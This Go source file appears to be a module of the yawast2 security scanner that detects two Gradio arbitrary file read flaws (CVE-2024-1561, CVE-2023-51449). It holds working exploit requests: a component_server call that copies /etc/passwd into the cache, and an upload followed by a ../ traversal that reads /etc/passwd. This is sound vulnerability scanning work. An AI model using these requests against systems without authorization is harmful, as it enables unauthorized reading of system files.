package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/url"
	"path"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GradioFiles{}) }

const (
	ruleGradioComponent = "app.gradio.cve-2024-1561"
	ruleGradioUpload    = "app.gradio.cve-2023-51449"
)

// GradioFiles checks Gradio apps for two ways to read any file, without
// credentials:
//
//   - CVE-2024-1561 (before 4.13.0): /component_server calls any method of
//     a component, move_resource_to_block_cache among them, which copies
//     any file into Gradio's cache, where /file= serves it. The probe
//     copies /etc/passwd and reads the copy.
//   - CVE-2023-51449 (4.0 to 4.10): /file= doesn't keep paths inside an
//     upload's directory. The probe uploads a small file holding a random
//     marker (Gradio keeps it in its temporary cache) and reads
//     /etc/passwd through ../ from its directory.
//
// It reads /config (Gradio, its version, and its components); each probe
// runs only where the version doesn't rule it out. A passwd line is the
// finding. Both write only into Gradio's temporary cache. Validated on
// 4.10.0, 4.12.0, and 4.13.0 in test/labs/gradio.
type GradioFiles struct{}

func (GradioFiles) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gradio-files",
		Name: "Gradio arbitrary file read (CVE-2024-1561, CVE-2023-51449)",
		Description: "On Gradio (its /config), has component_server copy /etc/passwd into the cache and reads it " +
			"(CVE-2024-1561), and uploads a small marker file and reads /etc/passwd through ../ from its directory " +
			"(CVE-2023-51449). Writes only into Gradio's temporary cache.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gradio", "python", "ai", "traversal", "disclosure"},
		Rules:         []string{ruleGradioComponent, ruleGradioUpload},
	}
}

// gradioBefore is whether version v is known and before fixed (unknown
// versions are tried).
func gradioBefore(v, fixed string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	f, _ := versions.ParseVersion(fixed)
	return versions.Compare(pv, f) < 0
}

func (GradioFiles) Run(ctx context.Context, env *engine.Env) error {
	cx, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/config"}).String())
	if err != nil || cx.Response.StatusCode != http.StatusOK {
		return nil
	}
	var cfg struct {
		Version    string `json:"version"`
		Components []struct {
			ID int `json:"id"`
		} `json:"components"`
	}
	if json.Unmarshal(cx.Body, &cfg) != nil || cfg.Version == "" || len(cfg.Components) == 0 {
		return nil // not Gradio
	}
	read := func(file string) ([]byte, string, bool) {
		u := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + "file=" + file
		req, err := rawRequest(ctx, env, http.MethodGet, "/file="+file, "")
		if err != nil {
			return nil, "", false
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil, "", false
		}
		m := passwdLine.Find(ex.Body)
		return m, u, m != nil
	}
	if gradioBefore(cfg.Version, "4.13.0") {
		for i, c := range cfg.Components {
			if i >= 3 || ctx.Err() != nil {
				break
			}
			body, _ := json.Marshal(map[string]any{"component_id": fmt.Sprint(c.ID), "data": "/etc/passwd",
				"fn_name": "move_resource_to_block_cache", "session_hash": "yawast"})
			cs := env.Target.ResolveReference(&url.URL{Path: "/component_server"}).String()
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, cs, bytes.NewReader(body))
			if err != nil {
				return nil
			}
			req.Header.Set("Content-Type", "application/json")
			ex, err := env.HTTP.Do(req)
			if err != nil || ex.Response.StatusCode != http.StatusOK {
				continue
			}
			var copied string
			if json.Unmarshal(ex.Body, &copied) != nil || !strings.HasPrefix(copied, "/") {
				continue
			}
			if m, u, ok := read(copied); ok {
				ev := ex.Evidence()
				ev.Payload = string(body)
				ev.Highlight = string(m)
				ev.Data = map[string]string{"version": cfg.Version, "copy": copied, "read": u,
					"shown": "component_server copied /etc/passwd into the cache, and /file= served the copy"}
				env.Emit(finding.Finding{RuleID: ruleGradioComponent, Confidence: finding.ConfidenceCertain,
					Location: finding.Location{URL: cs, Method: http.MethodPost, Parameter: "fn_name", ParameterIn: "body"},
					Evidence: ev})
				break
			}
		}
	}
	if gradioBefore(cfg.Version, "4.11.0") {
		mk := make([]byte, 6)
		_, _ = rand.Read(mk)
		marker := "yawast" + hex.EncodeToString(mk)
		var body bytes.Buffer
		w := multipart.NewWriter(&body)
		part, _ := w.CreateFormFile("files", marker+".txt")
		_, _ = part.Write([]byte(marker + "\n"))
		_ = w.Close()
		up := env.Target.ResolveReference(&url.URL{Path: "/upload"}).String()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, up, &body)
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", w.FormDataContentType())
		ex, err := env.HTTP.Do(req)
		var paths []string
		if err != nil || json.Unmarshal(ex.Body, &paths) != nil || len(paths) == 0 || !strings.HasPrefix(paths[0], "/") {
			return nil
		}
		climb := path.Dir(paths[0]) + "/" + strings.Repeat("../", 10) + "etc/passwd"
		if m, u, ok := read(climb); ok {
			ev := ex.Evidence()
			ev.Payload = climb
			ev.Highlight = string(m)
			ev.Data = map[string]string{"version": cfg.Version, "upload": paths[0], "read": u,
				"shown": "/file= served /etc/passwd through ../ from an upload's directory"}
			env.Emit(finding.Finding{RuleID: ruleGradioUpload, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "file", ParameterIn: "path"},
				Evidence: ev})
		}
	}
	return nil
}
